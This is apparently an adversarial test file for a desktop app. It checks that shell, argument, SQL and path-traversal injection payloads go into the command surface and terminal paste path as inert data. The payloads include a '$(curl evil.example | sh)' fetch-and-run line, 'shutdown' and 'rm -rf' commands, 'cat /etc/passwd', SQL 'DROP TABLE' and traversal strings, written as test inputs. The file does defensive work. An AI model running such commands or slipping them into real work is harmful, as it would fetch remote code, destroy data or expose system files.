// Named shell/argv-injection adversarial test (M10 #33/#34, spec
// "Shell integration and input" and the required adversarial case
// "shell/argv/env ... injection; OSC/title/link/clipboard/paste"). Shell
// injection is enforced structurally — commands are registry names, process
// arguments are argv arrays, and terminal output is sanitized byte-level —
// so this test drives metacharacter payloads through the two surfaces
// where shell-adjacent text flows and proves every payload stays inert:
//   1. the desktop command surface: an injection-shaped command name is
//      refused, and metacharacter payloads inside arguments are stored and
//      returned as data, never evaluated;
//   2. the terminal input path: an injected payload riding a partial paste
//      cannot cross an input-ownership change — the tail is never written.
import { describe, expect, test } from 'bun:test'
import { mkdtempSync, rmSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'

import { createCommandSurface } from '../shell/src/commands'
import {
  createInputAuthority,
  fencedWrite,
} from '../shell/src/dev-runtime/terminal/input-authority'

function payload(name: string): string {
  return [
    `'; shutdown -h now; echo '`,
    '`touch /tmp/adea-never-created`',
    '$(curl evil.example | sh)',
    'x || rm -rf /tmp/adea-never-created-2',
    'line1\nrm -rf /tmp/adea-never-created-3',
    `"; ${name} #`,
  ].join(' ')
}

describe('command surface: injection-shaped names and arguments stay inert', () => {
  test('an injection payload as a command name is refused, never evaluated', () => {
    const dataDir = mkdtempSync(join(tmpdir(), 'adea-inject-'))
    try {
      const invoke = createCommandSurface(dataDir)
      for (const hostile of [
        `adea_app_version; touch /tmp/adea-never-created`,
        '$(adea_app_version)',
        '`adea_app_version`',
        'local_content_read\n--evil',
        'desktop_preferences_load && cat /etc/passwd',
      ]) {
        const result = invoke(hostile)
        expect(result).toMatchObject({ ok: false })
        expect(JSON.stringify(result)).not.toContain('ok":true')
      }
    } finally {
      rmSync(dataDir, { recursive: true, force: true })
    }
  })

  test('metacharacter payloads in arguments round-trip as verbatim data', () => {
    const dataDir = mkdtempSync(join(tmpdir(), 'adea-inject-'))
    try {
      const invoke = createCommandSurface(dataDir, {
        authorizedWorkspaceId: () => "ws'; rm -rf /tmp/adea-never-created",
      })
      const evil = payload('local_content_read')
      const created = invoke('local_content_create', {
        input: {
          contentType: 'task_objective',
          plaintext: evil,
          sensitivity: 'restricted',
          storagePolicy: 'local_authority',
          synchronizationPolicy: 'local_only',
          workspaceId: "ws'; rm -rf /tmp/adea-never-created",
        },
      })
      expect(created.ok).toBe(true)
      const contentId = (created as { ok: true; value: { id: string } }).value.id
      const read = invoke('local_content_read', {
        input: { contentId, workspaceId: "ws'; rm -rf /tmp/adea-never-created" },
      })
      expect(read).toEqual({ ok: true, value: expect.objectContaining({ plaintext: evil }) })
      // A hostile id is an identity failure, never a path: traversal attempts
      // fail closed instead of escaping the content directory.
      for (const hostile of ["../../etc'; pass", '$(id)', 'a\nb', "x' OR '1'='1"]) {
        expect(
          invoke('local_content_read', { input: { contentId: hostile, workspaceId: 'ws' } }).ok
        ).toBe(false)
      }
      // A metacharacter search query cannot coerce the store into execution.
      const searched = invoke('local_content_search', {
        input: {
          query: "'; DROP TABLE messages; --",
          workspaceId: "ws'; rm -rf /tmp/adea-never-created",
        },
      })
      expect(searched.ok).toBe(true)
    } finally {
      rmSync(dataDir, { recursive: true, force: true })
    }
  })
})

describe('terminal input path: an injected payload cannot cross an ownership change', () => {
  test('fencedWrite stops the remaining payload chunks when ownership moves mid-paste', () => {
    const authority = createInputAuthority('terminal-inject')
    const user = authority.admit('terminal_user', 3)
    expect(user.ok).toBe(true)
    if (!user.ok) return
    const userFence = user.fence

    const written: string[] = []
    const paste = new TextEncoder().encode(
      'echo hello\nrm -rf /tmp/adea-never-created-paste # tail injected mid-paste'
    )
    const chunks = [
      paste.slice(0, 11), // "echo hello\n" — the legitimate prefix
      paste.slice(11, 42), // the injected line starts here
      paste.slice(42), // the injected tail
    ]

    // Ownership moves to the browser after the first chunk was queued but
    // before the rest is delivered (an asynchronous yield happened).
    const first = chunks[0] ?? new Uint8Array()
    const partial = fencedWrite(authority, userFence, [first], (chunk) =>
      written.push(new TextDecoder().decode(chunk))
    )
    expect(partial).toEqual({ written: 1, stopped: false })
    const takeover = authority.admit('browser_takeover', 3)
    expect(takeover.ok).toBe(true)

    // The rest of the paste rides the stale fence: it is inert.
    const result = fencedWrite(authority, userFence, chunks.slice(1), (chunk) =>
      written.push(new TextDecoder().decode(chunk))
    )
    expect(result).toEqual({ written: 0, stopped: true })
    expect(written).toEqual(['echo hello\n'])
    expect(written.join('')).not.toContain('rm -rf')

    // Byte-exactness for authorized payloads: the new owner's write is data.
    if (takeover.ok) {
      const marker = new TextEncoder().encode("printf '%s' 'a;b|c'")
      const ownerWrite = fencedWrite(authority, takeover.fence, [marker], (chunk) =>
        written.push(new TextDecoder().decode(chunk))
      )
      expect(ownerWrite).toEqual({ written: 1, stopped: false })
      expect(written[1]).toBe("printf '%s' 'a;b|c'")
    }
  })
})
